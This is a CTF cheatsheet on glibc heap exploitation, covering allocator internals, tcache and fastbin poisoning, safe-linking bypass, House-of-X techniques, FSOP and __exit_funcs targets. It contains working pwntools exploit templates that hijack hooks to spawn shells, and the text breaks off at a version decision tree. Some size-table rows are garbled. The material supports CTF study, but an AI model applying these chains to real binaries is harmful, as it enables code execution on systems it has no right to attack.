# Heap Exploitation (glibc) — Hard CTF Pwn Cheatsheet

> The deepest pwn rabbit hole. Modern CTF heap = tcache poisoning + safe-linking bypass + FSOP + `__exit_funcs` (post-`__malloc_hook` era). CTF reality: 80% of heap challenges are solved by 4 techniques (UAF, double-free → tcache dup, tcache poisoning, FSOP). The other 20% need a specific House-of-X.
> **Beginner path**: read §0–§4 once to understand the allocator. Then §5–§8 for the modern bug-class arsenal. The House-of-X family (§9–§12) becomes intuitive once you understand the allocator invariants they violate.

---

## 0. The mental model (read this first)

Every heap challenge has 5 walls (in difficulty order):

1. **Primitive wall** — what does the bug give you? (UAF read? UAF write? double-free? heap overflow? off-by-one?). The primitive determines which attack family is reachable.
2. **glibc-version wall** — which glibc? Each version removed mitigations or added them. tcache (2.26), safe-linking (2.32), `__malloc_hook` removal (2.34). Same payload doesn't port between versions.
3. **Allocation wall** — what allocator calls can you trigger? (How many malloc/free, what sizes, what writes between?) You need to "groom" the heap into the layout your attack requires.
4. **Target wall** — what do you write to gain RCE? (`__malloc_hook` <2.34, `__exit_funcs` ≥2.34, `_IO_FILE` vtable for FSOP, `tls_dtor_list`, a chunk that becomes a function pointer.)
5. **Sandbox wall** — seccomp blocks `execve`? Then your RCE primitive must lead to ORW (open/read/write) — usually via setcontext or stack-pivot + ROP.

**Easy CTF** = wall 1+2+3 easy (clear UAF, modern glibc, plenty of allocations). Win: tcache poisoning → overwrite `__free_hook` (pre-2.34) or `__exit_funcs` (post-2.34).
**Hard CTF** = walls 2+3+5 stacked. Modern glibc, restricted allocations (e.g. only fixed sizes, capped count), seccomp on top. Win: chain 2–3 techniques.

### Signals it's a heap challenge

- Menu-driven binary: "1. add note, 2. delete note, 3. view note, 4. edit note, 5. exit".
- Binary has `malloc`/`free`/`calloc`/`realloc` in its imports.
- Challenge gives you a `libc.so.6` — almost always means a libc leak is part of the solution.
- Allocation primitive: input is a struct stored in malloc'd chunk with `name`, `size`, `content` pointers.
- Free without pointer-clearing → UAF candidate.
- Edit-after-free → UAF write primitive.
- Free called twice on same chunk → double-free candidate.
- "Size" controlled by user but read more bytes than allocated → heap overflow.

### Identification — 60-second triage

```bash
file ./chal
checksec --file=./chal
ldd ./chal                                    # which libc?
strings ./libc.so.6 | grep "GLIBC"            # version (e.g., "GLIBC 2.31")
strings ./chal | head -30                     # menu options reveal structure
nm ./chal | grep -E "malloc|free|calloc|realloc"
```

Then open in Ghidra/IDA, identify:
- Where are chunks allocated?
- Where are pointers stored (globals/array/struct)?
- After free: is the pointer set to NULL? (no = UAF)
- Are size + content read consistently? (mismatch = heap BOF)

---

## 1. Heap fundamentals — chunks and bins

### 1.1 What is a chunk?

`malloc(N)` returns a pointer to N bytes of usable memory. Internally, the allocator carved a slightly larger region called a **chunk**. The chunk has hidden metadata.

```
chunk layout (in-use):
+---------------------+  ← chunk address (pointer arithmetic base)
|  prev_size (8B)     |  ← size of previous chunk if prev_in_use=0; else userspace
+---------------------+
|  size + flags (8B)  |  ← chunk size | A | M | P (3 low bits = flags)
+---------------------+  ← user pointer (what malloc returns)  = chunk + 0x10
|  user data...       |
|  ...                |
+---------------------+

chunk layout (freed, in a bin):
+---------------------+
|  prev_size (8B)     |
+---------------------+
|  size + flags (8B)  |
+---------------------+
|  fd  (8B)           |  ← forward pointer (next in bin's list)
+---------------------+
|  bk  (8B)           |  ← backward pointer (large/small/unsorted only)
+---------------------+
|  ...                |
+---------------------+
```

`P` = `PREV_INUSE` (bit 0) — is the *previous* chunk in use?
`M` = `IS_MMAPPED` (bit 1) — allocated via mmap instead of sbrk.
`A` = `NON_MAIN_ARENA` (bit 2) — chunk belongs to a thread's arena, not main_arena.

The high bits of the `size` field are the chunk size (always a multiple of 16 on 64-bit). So `chunk->size & ~7` gives the actual size.

### 1.2 Sizes (the math)

| Allocation size | Chunk size (incl. metadata) | Notes |
|---|---|---|
| `malloc(0)` | 0x20 | min chunk size 0x20 (header 0x10 + space for fd 0x10) |
| `malloc(1-24)` | 0x20 | |
| `malloc(25-40)` | 0x30 | rounds up to next multiple-of-16 |
| `malloc(41-56)` | 0x40 | |
| ... | ... | |
| `malloc(0x418)` | 0x420 | last tcache size by default |
| `malloc(0x419-0x88)` | 0x420 | |
| `malloc(0x89-0x408)` | unsorted | "large" |

Quick formula: `chunk_size = (request + 0x18) & ~0xF`, minimum 0x20.

Or more practically: `chunk_size = max(0x20, request_rounded_up_to_16 + 0x10)`.

### 1.3 The bins — where freed chunks go

When you `free(p)`, the chunk is added to a "bin" (linked list) for reuse.

| Bin                  | Sizes (default glibc 2.31+)                                    | Discipline        | Per-thread? |
|----------------------|---------------------------------------------------------------|-------------------|-------------|
| **tcache**           | 0x20 – 0x420 (7 entries per bin; 64 bins)                      | LIFO (singly-linked) | YES        |
| **fastbin**          | 0x20 – 0x80                                                    | LIFO (singly-linked) | per-arena  |
| **unsorted bin**     | any size not in tcache/fastbin/small (overflow holding pen)    | FIFO (doubly-linked) | per-arena  |
| **small bin**        | 0x20 – 0x3f0                                                   | FIFO (doubly-linked) | per-arena  |
| **large bin**        | ≥ 0x400                                                        | size-sorted (doubly-linked) | per-arena |
| **top chunk**        | wilderness — never bin'd                                        | grow-from         | per-arena   |

**Order of preference** when malloc looks for a chunk:
1. tcache (fastest, per-thread, no locks).
2. fastbin.
3. small bin (exact size).
4. unsorted bin (scanned to sort + return exact match).
5. large bin.
6. top chunk (carve from).
7. sysmalloc (more memory from OS).

### 1.4 tcache (the modern primary cache)

Introduced in **glibc 2.26**. Each thread has its own tcache (an array of 64 singly-linked LIFO bins). On free of a small chunk (≤0x418 = 0x420 actual size), the chunk goes to tcache first. On malloc, tcache is checked first.

```
tcache layout:
tcache_perthread_struct (in heap):
+---------------------+
| counts[64]   16-bit array — how many chunks in each bin
+---------------------+
| entries[64]  pointer array — head of each tcache bin
+---------------------+

each tcache bin chunk:
chunk + 0x10:  next (fd) pointer to next freed chunk
chunk + 0x18:  key — anti-double-free key (added in 2.29)
```

Default: 7 chunks per bin max. Adding 8th overflows to fastbin/unsorted/small/large.

### 1.5 Safe-linking (glibc 2.32+) ⭐

In tcache and fastbin, the **`fd` pointer is XOR'd** with `(chunk_addr >> 12)`:

```c
#define PROTECT_PTR(pos, ptr) ((mangled_ptr)((((size_t)pos) >> 12) ^ ((size_t)ptr)))
#define REVEAL_PTR(ptr)       PROTECT_PTR(&ptr, ptr)
```

So a freed chunk's "next" pointer is not the raw pointer but `pos>>12 ^ next`. **To craft a fake fd, you must know the chunk's address** (specifically, its top 52 bits).

Bypass = **leak a heap address** (any heap pointer reveals `pos>>12` for that chunk).

### 1.6 Tcache key (glibc 2.29+)

To detect double-free in tcache, each freed chunk gets a `key` written at `chunk + 0x18` (just after fd). The key is the address of the per-thread tcache struct.

On free, if key already matches → "double free or corruption (fasttop)" abort.

**Bypass**: zero out the key before second free. Possible with a UAF write or off-by-one.

### 1.7 Visualization with pwndbg

```
pwndbg> heap                                  # show all chunks
pwndbg> bins                                  # all bins
pwndbg> tcachebins                            # tcache bins
pwndbg> fastbins                              # fast bins
pwndbg> smallbins                             # small bins
pwndbg> unsortedbin
pwndbg> largebins
pwndbg> top_chunk
pwndbg> vis_heap_chunks                       # visualize heap
pwndbg> arena                                 # main_arena state
pwndbg> arenas                                # all arenas (multi-threaded)
pwndbg> malloc_chunk <addr>                   # decode chunk metadata
```

GEF equivalents: `heap chunks`, `heap bins`, `heap arenas`.

---

## 2. The bug-class catalog (what gives you what primitive)

### 2.1 Use-After-Free (UAF)

```c
char *p = malloc(0x20);
free(p);
// p still holds the pointer; allocator may reuse the chunk
strcpy(p, attacker_data);                     // UAF write!
```

**UAF read**: read after free → leak whatever the allocator wrote there (e.g., `fd` pointer = heap address; if chunk was in unsorted bin, `fd` = libc address).

**UAF write**: write to a freed chunk that's later malloc'd back into another structure → mutate that structure.

### 2.2 Double-free

```c
char *p = malloc(0x20);
free(p);
free(p);                                       // double free!
```

Tcache catches with the key (2.29+), but bypassable. Fastbin catches with single-step check (only checks tcache top vs newly-freed); easy to bypass with intermediate free.

Result: same chunk in tcache/fastbin twice → next two mallocs return same address → mid-stream control of metadata.

### 2.3 Heap overflow

```c
char *p = malloc(0x20);
read(0, p, 0x100);                             // writes 0xe0 bytes into adjacent chunks!
```

Overwrites `prev_size`, `size`, or even `fd`/`bk` of the next chunk → trigger bin attacks.

### 2.4 Off-by-one / null-byte overflow ⭐⭐

```c
char buf[0x20];
read(0, buf, 0x21);                            // 1 byte over
```

Overwrites only the lowest byte of next chunk's `size` field. Becomes "poison null byte". Special technique applies: §10.

### 2.5 Off-by-one (not null-byte)

```c
read(0, buf, 0x20);
buf[0x20] = userInput[0x20];                  // explicit oob write
```

Overwrites `size` of next chunk → can shrink/expand for House of Einherjar, House of Crust.

### 2.6 Arbitrary write (write-what-where)

Some challenges give you `*ptr = value` for attacker-controlled ptr+value. Skip allocator games and write directly to your target.

### 2.7 Arbitrary read

Less powerful than write but gives you libc leak free.

---

## 3. Tools — heap-specific gdb workflow

### 3.1 The setup

Make sure pwndbg or gef is installed. Run binary with ASLR off for stable debugging.

```bash
echo 0 | sudo tee /proc/sys/kernel/randomize_va_space      # root only
# Or per-process:
setarch -R ./chal
```

### 3.2 First-look commands

```
pwndbg> heap                                  # walk all chunks from start
pwndbg> bins                                  # all bins state
pwndbg> tcachebins                            # tcache only
pwndbg> tcache                                # show tcache struct
pwndbg> vis_heap_chunks                       # color-coded view
pwndbg> malloc_chunk <addr>                   # decode one chunk
pwndbg> arena                                 # current arena state
pwndbg> p main_arena                          # struct dump
pwndbg> p (void*)__malloc_hook                # check hooks (pre 2.34)
pwndbg> p (void*)__free_hook                  # check hook
```

### 3.3 Watching the heap evolve

```
pwndbg> b malloc
pwndbg> b free
pwndbg> commands
> heap
> c
> end
```

Or:

```
pwndbg> watch *0x1234abcd                     # break on write to address
```

### 3.4 Find symbols

```
pwndbg> p &system
pwndbg> p &__malloc_hook
pwndbg> p &__free_hook
pwndbg> p &__exit_funcs
pwndbg> p &_IO_2_1_stdout_
pwndbg> p &_dl_open_hook
pwndbg> p &setcontext+61                       # ! the gadget
pwndbg> info functions one_gadget              # not really; use one_gadget
```

### 3.5 pwntools heap helpers

```python
from pwn import *
elf = ELF('./chal')
libc = ELF('./libc.so.6')

# After leak:
libc.address = leak - libc.symbols['__libc_start_main'] - 0xea
log.success(f'libc base: {hex(libc.address)}')

# Common targets
free_hook    = libc.symbols['__free_hook']     # pre-2.34
malloc_hook  = libc.symbols['__malloc_hook']   # pre-2.34
exit_funcs   = libc.symbols['__exit_funcs']    # 2.34+
io_list      = libc.symbols['_IO_list_all']

# one_gadget
one_gadgets = [0xe3afe, 0xe3b01, 0xe3b04]      # from `one_gadget libc.so.6`
```

### 3.6 Identify libc from leak (when you don't have libc.so)

Use **libc-database** (online: libc.rip):

```bash
curl -X POST 'https://libc.rip/api/find' -d '{"symbols":{"puts":"7f...","read":"7f..."}}' -H 'Content-Type: application/json'
```

Or install local copy.

---

## 4. The universal heap challenge structure (menu-driven)

Most CTF heap challenges look like:

```c
struct note { char *content; size_t size; };
struct note notes[10];

void add() {
    int idx = read_int();
    notes[idx].size = read_int();
    notes[idx].content = malloc(notes[idx].size);
    read(0, notes[idx].content, notes[idx].size);
}
void delete(int idx) { free(notes[idx].content); }       // ← no NULL = UAF
void show(int idx) { puts(notes[idx].content); }
void edit(int idx) { read(0, notes[idx].content, notes[idx].size); }
```

Bugs to look for:
- `delete` doesn't zero `notes[idx]` → UAF.
- `edit` checks `size`, but `size` was the original allocation size, not the new chunk after reuse → potential overflow.
- `show` works on freed chunk → UAF read for leaks.

### 4.1 pwntools menu helper template

```python
from pwn import *
context.binary = elf = ELF('./chal')
libc = ELF('./libc.so.6')

def conn():
    if args.REMOTE: return remote('target.ctf.com', 31337)
    if args.GDB:    return gdb.debug('./chal', 'b *main\nc')
    return process('./chal')

io = conn()

def menu(opt):
    io.recvuntil(b'> ')
    io.sendline(str(opt).encode())

def add(idx, size, data):
    menu(1)
    io.recvuntil(b'idx: ');  io.sendline(str(idx).encode())
    io.recvuntil(b'size: '); io.sendline(str(size).encode())
    io.recvuntil(b'data: '); io.send(data)

def delete(idx):
    menu(2)
    io.recvuntil(b'idx: '); io.sendline(str(idx).encode())

def show(idx):
    menu(3)
    io.recvuntil(b'idx: '); io.sendline(str(idx).encode())
    return io.recvuntil(b'\n', drop=True)

def edit(idx, data):
    menu(4)
    io.recvuntil(b'idx: ');  io.sendline(str(idx).encode())
    io.recvuntil(b'data: '); io.send(data)

# === exploit below ===

add(0, 0x80, b'A'*8)
delete(0)
leak = u64(show(0).ljust(8, b'\x00'))           # leak from unsorted bin's fd
libc.address = leak - 0x3ebcA0                  # adjust based on glibc version
log.success(f'libc @ {hex(libc.address)}')

# ... more attack steps ...

io.interactive()
```

---

## 5. tcache attacks ⭐⭐⭐ (the modern bread-and-butter)

### 5.1 tcache poisoning — what it does

If you can write to a freed chunk's `fd` pointer (UAF write / double-free + edit), you control where the NEXT-NEXT malloc returns.

```
After free(A): tcache_bin -> A -> NULL
You overwrite A's fd to TARGET.
Now tcache_bin -> A -> TARGET (the allocator thinks TARGET is the next freed chunk)
malloc() returns A.
malloc() again returns TARGET — arbitrary write!
```

You can then `write` data to TARGET → arbitrary write primitive.

### 5.2 Safe-linking bypass (2.32+)

In safe-linking era, `fd` is mangled with `chunk_addr >> 12`. To write fake fd = `TARGET`:

```python
def safe_linking(addr, target):
    return (addr >> 12) ^ target
```

You must know `addr` (the chunk being freed). **Leak a heap address first** via UAF show on a chunk in tcache (tcache fd is mangled, but you can derive heap base from it: `leaked_fd << 12` reveals top bits).

### 5.3 Tcache poison template (2.32+ with leak)

```python
# Pre: have heap leak (some chunk's address) and libc leak
heap_base = some_chunk_addr & ~0xfff           # round to heap page

# Step 1: malloc + free two chunks of the same size
add(0, 0x40, b'A')
add(1, 0x40, b'B')
delete(0)
delete(1)
# tcache_bin -> chunk1 -> chunk0 -> NULL

# Step 2: overwrite chunk1's fd to point to target
target = libc.symbols['__free_hook']
mangled = (heap_base >> 12) ^ target
edit(1, p64(mangled))
# tcache_bin -> chunk1 -> __free_hook -> ???

# Step 3: drain tcache twice
add(2, 0x40, b'C')                              # returns chunk1
add(3, 0x40, p64(libc.symbols['system']))       # returns __free_hook ← overwritten!

# Step 4: trigger free_hook
add(4, 0x40, b'/bin/sh\x00')
delete(4)                                       # free("/bin/sh") → __free_hook("/bin/sh") = system("/bin/sh")
```

### 5.4 Tcache dup (double-free into tcache) ⭐⭐⭐

Most CTF-relevant for glibc <2.29 (no key) or with a key-bypass.

```python
add(0, 0x40, b'A')
delete(0)
delete(0)        # double-free!
# tcache_bin -> chunk0 -> chunk0 (loops)

# Now: malloc returns chunk0 the FIRST time, but the bin still has chunk0 in it.
add(1, 0x40, p64(target))
# This wrote to chunk0's fd. Next two mallocs:
add(2, 0x40, ...)                  # returns chunk0 again
add(3, 0x40, p64(libc.symbols['system']))   # returns target
```

For 2.29+, you need to bypass the key. After first free, chunk[0x18] = key. Edit it to 0 before second free:

```python
delete(0)
edit(0, b'A'*8 + b'\x00'*8)        # zeros the key
delete(0)                           # passes key check
```

(Requires UAF edit ability, which you usually have if you have UAF free.)

### 5.5 Tcache size manipulation — the "tcache stash" attack

For sizes > 0x420 (above tcache range), chunks go into unsorted/small/large bins. When a small bin has chunks and tcache for the same size is not full, glibc will "stash" small-bin chunks into tcache. If you corrupt a small-bin chunk's `bk` pointer, you can inject a fake chunk pointer into tcache.

(Called "tcache stash unlink" — historically broken in 2.29, fixed in 2.31. Still a CTF favorite for those versions.)

---

## 6. Fastbin attacks

### 6.1 The fastbin size check

Fastbins hold chunks 0x20–0x80 (32-bit: 0x10–0x40). When you malloc from fastbin, glibc checks that the chunk's `size` field matches the bin's expected size — but only LOOSELY: it must round to that size class.

### 6.2 Fastbin dup

Same as tcache dup but for fastbin. Requires bypassing fastbin's single-step double-free check ("double free or corruption (fasttop)").

```python
free(a)
free(b)
free(a)         # OK: fastbin only checks against TOP of bin, b != a
# fastbin: a -> b -> a -> ...

malloc()         # returns a
malloc()         # returns b
malloc()         # returns a
edit(a, fd→target)
malloc()         # returns target (if target's size field passes the check)
```

**Note:** `target`'s "size" field (the 8 bytes 8 bytes before what malloc returns) must match the fastbin size for the next malloc to succeed. Often you can use `main_arena+88` or similar address where the value happens to match.

### 6.3 Fastbin attack into `__malloc_hook` (classic, pre-2.34)

`__malloc_hook` is a function pointer in libc. Overwrite it → next malloc calls your function.

```python
# Want: malloc() to call system("/bin/sh") via one_gadget
# Need to write a fastbin "next" pointer to point at __malloc_hook - 0x23
# Because __malloc_hook - 0x23 has 0x7f at its "size" field — passes fastbin size check.

malloc_hook = libc.symbols['__malloc_hook']
target      = malloc_hook - 0x23

# Setup: 0x70-sized fastbin (because 0x7f at offset 0x23 from malloc_hook fits 0x70 bin)
add(0, 0x60, b'A'); delete(0); delete(0); delete(0)    # fastbin dup
add(1, 0x60, p64(target))                              # write fd
add(2, 0x60, b'A')                                      # consume
add(3, 0x60, b'A')                                      # consume
add(4, 0x60, b'A'*0x13 + p64(one_gadget))               # writes over __malloc_hook
# trigger malloc → boom
```

### 6.4 The `0x7f` trick

In glibc, `main_arena.top` lives in `__malloc_hook - 0x23` region. The value at `__malloc_hook - 0x10` is often 0x7f (as part of a flag word). Fastbin of size 0x70 will accept that as a valid size and link it.

---

## 7. Unsorted bin attacks

### 7.1 Unsorted-bin attack — write libc address to any place

If you can corrupt the `bk` pointer of a chunk in unsorted bin → on next malloc that scans the bin, glibc does:

```c
victim = unsorted_bin->bk;
victim->bk = unsorted_bin;        // unlinks
unsorted_bin->fd = victim;        // overwrites attacker-controlled victim->bk's previous value at &main_arena.bin[0]
```

Effect: `*(target + 0x10) = main_arena_unsorted_addr`. This writes a libc address to attacker-chosen target.

Classic targets:
- `global_max_fast` — set to large value → tons of malloc requests go through fastbin → bigger fastbin attack window.
- `_IO_2_1_stdout_._IO_buf_base` for FSOP stdout leak.

### 7.2 Why it works (the unlink)

The unsorted bin is doubly linked. The first chunk to be scanned (victim = bin->bk) is unlinked by:

```c
victim->fd = bin            (i.e., main_arena+88)
bin->bk   = victim->bk     (i.e., attacker's target+0x10)
```

So if victim->bk = (target - 0x10), then `bin->bk` is written with that value (correctly), AND `*(target - 0x10 + 0x10) = main_arena+88` (because that's where `bin->bk` field is in the unsorted bin struct interpretation).

The "+0x10" comes from the bk field's offset in the chunk struct.

### 7.3 Modern relevance

Glibc 2.28+ added unlink-checks that catch many unsorted-bin attacks. Still works in specific cases — useful as a "write libc to known location" trick when nothing else fits.

---

## 8. Common heap-leak techniques

Before any attack, you usually need **libc leak** and often **heap leak**.

### 8.1 Libc leak via unsorted bin

When a chunk is freed and goes to unsorted bin, its `fd`/`bk` point to `main_arena.bin[0]` (a libc address).

```python
# Allocate big enough to skip tcache
add(0, 0x500, b'A')                # too big for tcache
delete(0)                           # goes to unsorted bin
leak = u64(show(0).ljust(8, b'\x00'))
libc.address = leak - 0x3ebca0     # offset varies per glibc version
```

Find the exact offset: in gdb, after triggering the free, `p (void*)main_arena.bin[0]` — that's the leaked value. Subtract from leaked value to get libc base.

### 8.2 Heap leak via tcache fd

Tcache fd is mangled in safe-linking era, but it's still derivable.

```python
add(0, 0x40, b'A')
add(1, 0x40, b'B')                # prevent consolidation with top
delete(0)
mangled_fd = u64(show(0).ljust(8, b'\x00'))   # leaked mangled value
# Derive heap base:
heap_base = mangled_fd << 12       # this gives the top bits of the heap address
```

(Actually: `mangled_fd ^ (chunk_addr >> 12) == next_fd`. Since next_fd is 0 (only chunk in bin), `mangled_fd == chunk_addr >> 12`. So `chunk_addr = mangled_fd << 12`.)

### 8.3 Heap leak via fastbin fd (pre-2.32)

Same idea but no mangling pre-2.32.

### 8.4 Heap leak via UAF read of any heap pointer

`show()` on a chunk that contains another chunk's address (e.g., a struct stored inside).

---

## 9. House-of-X family — the named techniques

Each "House" violates an allocator invariant to gain a primitive. Below: when to use each.

### 9.1 House of Force ⭐ (glibc <2.29)

**Requirement:** ability to overwrite top chunk's `size` field.

**Primitive:** arbitrary alloc (anywhere in memory).

Set top chunk size to `0xffffffffffffffff` (-1). Then malloc a huge value that wraps the top → next malloc returns at attacker-chosen address.

```python
# Overflow into top chunk (small-bin chunk adjacent to top)
edit(0, b'A'*0x20 + p64(0xffffffffffffffff))   # overwrite top->size

# Compute target offset
target = elf.symbols['flag']
offset = target - (top_chunk_addr + 0x10)

# Allocate to land at target
add(1, offset, b'won')
```

**Removed in 2.29** (top chunk size check added).

### 9.2 House of Spirit ⭐⭐

**Requirement:** fake a chunk somewhere (stack, bss), then `free()` that fake chunk.

**Primitive:** put attacker-chosen address into tcache → next malloc returns there.

```python
# Construct fake chunk at stack address
fake = b'A'*8 + p64(0x41)            # size 0x40, PREV_INUSE=0
# (Need next-chunk size also valid: at fake+0x40, write p64(0x40))
# Place fake on stack via gets/read
write_to_stack(fake_addr - 0x10, ...)

# Free the fake address
free(fake_addr)

# Next malloc(0x30) returns fake_addr — and you control surrounding stack!
malloc(0x30)
```

### 9.3 House of Einherjar ⭐⭐ (off-by-one null byte)

**Requirement:** overflow last byte of next chunk's `size` field with `\x00` (poison null byte). This unsets `PREV_INUSE`.

**Primitive:** chunk overlap → use one chunk to overwrite another's metadata.

```c
// Chunks A | B | C, where A has off-by-one to B's size field.
// Write \x00 to B's size → B's PREV_INUSE is now 0.
// Free B → glibc thinks A is also free, consolidates A+B.
// But B's prev_size is attacker-controlled → backwards consolidation skips A entirely, "consolidating" into a fake chunk we made.
```

Classic chain — see Nightmare's house-of-einherjar tutorial for full walkthrough.

### 9.4 House of Orange ⭐⭐ (the no-free challenge)

**Requirement:** challenge has NO `free()` available. Heap overflow into top chunk.

**Primitive:** trigger libc free via malloc-too-big shrinking top chunk → consolidation creates unsorted chunk → use FSOP to RCE.

Famous. The seminal 2016 HITCON exploit.

### 9.5 House of Roman

**Requirement:** UAF + leak.

**Primitive:** combine fastbin attack into `__malloc_hook` with a libc leak via unsorted, all in one chain. Useful when allocations are restricted.

### 9.6 House of Botcake ⭐⭐ (modern, 2.29+)

**Requirement:** double-free in tcache (bypass the key).

**Primitive:** chunk overlap.

Idea: fill tcache (7 chunks), then free one more so it goes to unsorted, then free a chunk-in-tcache again. The second free of a tcache chunk after unsorted is filled will not trip the key check (since the chunk in tcache differs from the one in unsorted that has the key).

Effective on 2.29–2.31 era.

### 9.7 House of Husk

**Requirement:** ability to overwrite `printf`'s internal `__printf_arginfo_table` pointer.

**Primitive:** when a custom format spec is encountered, that table is consulted. Custom spec via attacker-controlled pointer = RCE.

Niche. Useful when allocator-only RCE doesn't work but you have arbitrary write.

### 9.8 House of Banana / Tangerine / Husk / Crust / etc.

Modern (2.34+) techniques that combine FSOP, ld.so primitives, and tcache+key bypasses. Each fits a specific scenario:

- **Banana**: corrupts `_rtld_global._dl_load_lock` to gain control via `dl_init` callback.
- **Tangerine**: targets `tls_dtor_list`.
- **Crust**: variations of einherjar for new glibc.

Reading the original write-ups (linked §17) is the best path.

### 9.9 The unlink macro (largebin/smallbin) ⭐⭐

Classic. Manipulate `fd`/`bk` of a freed chunk in a doubly-linked bin to trigger:

```
unlink: FD = victim->fd; BK = victim->bk; FD->bk = BK; BK->fd = FD;
```

With attacker-controlled FD and BK: `FD->bk = BK` writes BK to address (FD + 0x18). Write-what-where.

Modern glibc adds checks: `FD->bk == victim && BK->fd == victim`. To pass, point FD and BK at fake regions where the appropriate fields contain `&victim`.

```python
# Fake: pointer P (e.g. notes[0]) holds the chunk addr.
# Set FD = &P - 0x18 (so FD->fd = P holds victim)
# Set BK = &P - 0x10 (so BK->bk = P holds victim)
# Then BK->fd = FD writes (&P - 0x18) to (&P - 0x10) — chaos? Actually used in different ways.
# Result depends on layout but classic outcome: notes[0] points to a controllable address.
```

---

## 10. Off-by-one / poison null byte attacks

Most CTF off-by-ones write a single `\x00` (e.g., `strcpy` terminator off by one).

### 10.1 What it does

Adjacent chunk's `size` field is `0x91` (chunk size 0x90, PREV_INUSE=1). After `\x00` write: becomes `0x90` (PREV_INUSE=0, size 0x90 — same size but flag flipped).

Now if you free the chunk in front, glibc thinks the previous chunk is free too → backwards consolidation using `prev_size` field. If you controlled `prev_size` to a large value → consolidates into a fake chunk that overlaps your own controlled chunk.

### 10.2 Classic chain (House of Einherjar variant)

1. Allocate A, B, C (B is the victim).
2. Off-by-one null on A → kills B's PREV_INUSE.
3. Fill A's last bytes with `prev_size = B's distance from a fake chunk`.
4. Free C → C's `chunk + prev_size` consolidation now reaches into your fake chunk OR an existing controlled chunk.
5. The new big chunk overlaps your data → next alloc gives you control over previously-allocated metadata.

This is universal off-by-one heap chain. Practice on Nightmare's einherjar lab.

---

## 11. FSOP — File Stream Oriented Programming ⭐⭐⭐

When you have arbitrary write (e.g., from tcache poisoning) but `__malloc_hook`/`__free_hook` are removed (≥2.34), target `_IO_FILE` structures (stdin/stdout/stderr).

### 11.1 The `_IO_FILE` struct (the relevant fields)

```c
struct _IO_FILE_plus {
    struct _IO_FILE file;
    const struct _IO_jump_t *vtable;     // ← vtable pointer
};

struct _IO_FILE {
    int _flags;
    char *_IO_read_ptr;
    char *_IO_read_end;
    ...
    void *_lock;
    ...
};
```

When `puts` / `printf` / `fwrite` / etc. are called, they dispatch through the vtable. If you overwrite the vtable pointer → control next call.

### 11.2 Vtable check (since glibc 2.24)

Glibc validates vtable address is within a known range (`_IO_vtables` section). Bypass: point to a *fake* vtable WITHIN the section but at the wrong offset → call wrong function.

Or use **`_IO_str_jumps`** / **`_IO_wstr_jumps`** which are also valid vtables but have different behavior.

### 11.3 House of Apple 2 (the modern FSOP technique)

The most CTF-relevant modern FSOP attack:

1. Overwrite `_IO_2_1_stdout_._flags` to something with `_IO_USER_BUF | _IO_LINKED`.
2. Overwrite `_IO_2_1_stdout_._wide_data->_wide_vtable` (which is NOT validated like the main vtable!) to a fake vtable.
3. Trigger a write to stdout (e.g., `puts`).
4. The dispatched function — under your control — calls your gadget.

```python
# (Sketch — full chain has many fields)
# After tcache poisoning gives arbitrary write at stdout:
fake_wide_vtable = libc.address + offset_in_libc       # somewhere with controllable bytes
fake_function    = libc.symbols['system']

payload  = b'A' * 0x10                                  # _flags
payload += p64(0)                                       # ...
# ... fields ...
payload += p64(fake_wide_vtable)
# write to _wide_data, etc.

# Or simpler: directly call setcontext.
```

Full payload generators exist (search "house of apple2 template").

### 11.4 House of Pig

When you only have ONE allocation and free, but get arbitrary write — use FSOP via `stdin`'s `_IO_FILE` to trigger libc to set up an attacker-controlled call.

### 11.5 House of Cat

2.34+ technique using `_IO_wfile_overflow` -> `_IO_wdoallocbuf` -> `_IO_switch_to_wget_mode` chain that ultimately reaches setcontext-via-rdx.

---

## 12. Post-`__malloc_hook` era — modern targets ⭐⭐⭐

glibc 2.34 removed `__malloc_hook`, `__realloc_hook`, `__memalign_hook`, `__free_hook`. So the classic "write to hook → RCE" doesn't work. New targets:

### 12.1 `__exit_funcs` ⭐⭐⭐

`__exit_funcs` is a linked list of callback functions called on `exit()`. Each entry has a function pointer + argument.

In glibc 2.34+, the function pointer is **encrypted** with PTR_MANGLE:

```c
fn_ptr = pointer ROL 0x11
encrypted = fn_ptr XOR fs:0x30        // fs:0x30 = pointer_guard
```

So to write a fake entry pointing to system: `encrypted = ROL(system, 0x11) XOR pointer_guard`.

**You need to leak `pointer_guard`** — usually via TLS or stack. Sometimes leakable via printf %p or via reading [TCB + 0x30].

### 12.2 `tls_dtor_list` ⭐⭐

Similar to `__exit_funcs` — TLS destructors called on thread exit. Also PTR_MANGLE'd.

### 12.3 setcontext gadget ⭐⭐⭐

`setcontext+61` (offset varies per glibc) restores all registers from a `ucontext_t` struct pointed to by `rdx`. Universal "set all registers" gadget — perfect for ROP without a stack pivot.

```python
# Goal: ROP starting from "rdx = controlled_addr, then call setcontext+61"
# setcontext+61 reads from rdx and sets rsp, rip, rdi, rsi, etc.

# Place ucontext_t at controlled_addr
fake_ucontext = bytearray(0x200)
fake_ucontext[0xa0:0xa8] = p64(new_rsp)       # restore rsp to ROP chain
fake_ucontext[0xa8:0xb0] = p64(new_rip)       # rip to call
fake_ucontext[0x68:0x70] = p64(rdi_value)
fake_ucontext[0x70:0x78] = p64(rsi_value)
fake_ucontext[0x88:0x90] = p64(rdx_value)
# Trigger: arbitrary write the address of setcontext+61 into a function pointer; set rdx beforehand.
```

Many modern heap exploits end in setcontext + a small ROP chain in the fake ucontext for ORW.

### 12.4 `_rtld_global` / `_dl_*` ⭐ (House of Banana)

The dynamic linker structures are writable and contain callback function pointers used during library load/unload. Pre-2.34 these are easier; some still hold for 2.34+.

### 12.5 ld.so primitives

`_dl_audit_preinit`, `_dl_init` chains. Highly specific to glibc version.

### 12.6 The modern endgame template

```
1. Get heap leak (UAF read of mangled fd → infer heap base).
2. Get libc leak (UAF read of unsorted bin chunk).
3. Tcache poison to gain arbitrary write at a known target.
4. Target = `_IO_2_1_stdout_` vtable + setcontext glue (House of Apple 2)
   OR target = `__exit_funcs` (with leaked pointer_guard).
5. Construct fake ucontext for ORW or execve.
6. Trigger (next exit / next puts / next free).
```

---

## 13. Sandbox + heap = ORW chain

When seccomp blocks `execve`, you can't `system("/bin/sh")`. You must build ORW (open + read + write) via:
- Arbitrary call → `setcontext` with ucontext containing the ORW ROP chain.
- ucontext sets rsp to point at attacker's ROP chain that does `open("flag", 0)`, `read(3, buf, 100)`, `write(1, buf, 100)`.

See sandbox-seccomp.md (next cheatsheet) for full ORW primitives.

---

## 14. Decision tree per glibc version

```
Identify glibc version: strings ./libc.so.6 | grep "GLIBC release"

== 2.23 (pre-tcache) ==
